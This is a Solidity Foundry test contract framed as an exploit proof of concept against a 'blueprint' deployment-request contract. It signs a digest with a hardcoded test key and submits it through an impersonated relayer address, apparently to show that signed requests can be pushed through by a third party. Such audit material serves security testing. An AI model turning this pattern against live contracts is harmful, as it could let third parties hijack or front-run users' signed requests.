// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_220_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        bytes32 pid = keccak256("nonzero-project-l04");
        string memory proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        address relayer = address(0xBEEF);
        vm.prank(relayer);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, serverURL, sig);

        assertTrue(requestID != bytes32(0), "withSig flow did not produce requestID");
    }
}
